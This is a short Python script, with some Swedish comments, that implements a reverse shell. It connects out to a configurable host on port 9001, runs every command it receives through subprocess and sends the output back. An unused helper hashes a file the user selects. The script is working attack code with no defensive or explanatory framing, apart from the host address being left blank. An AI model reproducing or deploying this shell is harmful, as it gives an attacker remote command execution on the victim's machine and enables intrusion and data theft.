from pathlib import Path
import hashlib
import os
import socket
import subprocess 

host = "" #IP address
port = 9001 #Vilken nätverksport som ska användas för att ansluta till servern
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

def socket_creation():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        print("Socket created successfully.")
        return s
    except socket.error as e:
        print(f"Socket creation failed: {e}")
        return None
    

def connect():
    try:
        s.connect((host, port))
        print(f"Connected to {host}:{port}")
        while True:
            command = s.recv(4096).decode()
            if command.lower() == "exit":
                break
            output = subprocess.getoutput(command)
            s.sendall(output.encode())
        return s
    except socket.error as e:
        print(f"Connection failed: {e}")
        return None

def select_file():
    path = Path(input("Enter file path: ").strip('"'))

    if not path.is_file():
        print("File does not exist.")
        return None

    with path.open("rb") as f:
        data = f.read()

    print(f"Filename: {path.name}")
    print(f"Size: {len(data)} bytes")
    print(f"SHA-256: {hashlib.sha256(data).hexdigest()}")

    return path

socket_creation()
connect()
#selected_file = select_file()